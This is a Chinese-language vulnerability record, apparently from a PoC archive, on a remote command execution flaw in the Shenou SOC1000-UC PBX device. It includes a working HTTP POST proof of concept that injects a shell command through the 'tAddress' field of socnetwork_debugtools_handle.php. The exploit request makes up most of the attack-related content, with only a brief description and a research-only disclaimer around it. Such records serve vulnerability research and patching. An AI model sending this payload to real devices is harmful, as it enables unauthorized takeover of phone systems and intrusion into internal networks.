---
title: 申瓯通信 SOC1000-UC PBX设备 /admin/modules/socnetwork/views/socnetwork_debugtools_handle.php 命令执行漏洞
cve: ''
severity: 高危
type: 命令执行
vendor: ''
product: 申瓯通信SOC1000-UC PBX设备
published: '2025-08-08'
poc: Public
language: http
source: https://gobysec.net/updates#Shenou
biupoc_url: https://poc.biu.life/ti/iAYy2EyTWgzde08jEFjIINiN7toLKX36cvsJ1S36kXJGsWu7QPN6tKhQ_DTyk4sxwMvCZ0hRwRUQtTH_6jGBkDzmDtIdPK2IBvm0Ls5-x6ULT-xiBAB39B49nJi8Z3aSVlLrmH7tShGzaAM2n5fi4coKaKJ_u6tX4v6PLz9BdJRxSJaDap7S
references:
- https://www.ddpoc.com/DVB-2025-9839.html
- https://www.ddpoc.com/DVB-2025-9007.html
- https://bdziyi.com/66181/
---

# 申瓯通信 SOC1000-UC PBX设备 /admin/modules/socnetwork/views/socnetwork_debugtools_handle.php 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iAYy2EyTWgzde08jEFjIINiN7toLKX36cvsJ1S36kXJGsWu7QPN6tKhQ_DTyk4sxwMvCZ0hRwRUQtTH_6jGBkDzmDtIdPK2IBvm0Ls5-x6ULT-xiBAB39B49nJi8Z3aSVlLrmH7tShGzaAM2n5fi4coKaKJ_u6tX4v6PLz9BdJRxSJaDap7S) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：命令执行
- **影响产品**：申瓯通信SOC1000-UC PBX设备
- **收录日期**：2025-08-08
- **PoC 状态**：Public

## 描述

申瓯通信 SOC1000-UC PBX设备是一款用于企业通信的电话交换设备，支持多种通信协议和功能。SOC1000-UC设备的 socnetwork_debugtools_handle 接口存在远程命令执行漏洞，攻击者可以通过构造特定的请求在目标设备上执行任意命令，从而控制设备、窃取敏感信息或进一步攻击内网。

## PoC

```http
POST /admin/modules/socnetwork/views/socnetwork_debugtools_handle.php HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Safari/537.36
Content-Type: application/x-www-form-urlencoded

tAddress=127.0.0.1;id&tCount=
```

独立文件：[`pocs/2025/2025_申瓯通信-soc1000-uc-pbx设备-admin-modules-socnetwork-views-socnetwork-debugtools-handle-php-命令执行.http`](../../pocs/2025/2025_申瓯通信-soc1000-uc-pbx设备-admin-modules-socnetwork-views-socnetwork-debugtools-handle-php-命令执行.http)


## 参考链接

- 来源：https://gobysec.net/updates#Shenou
- https://www.ddpoc.com/DVB-2025-9839.html
- https://www.ddpoc.com/DVB-2025-9007.html
- https://bdziyi.com/66181/
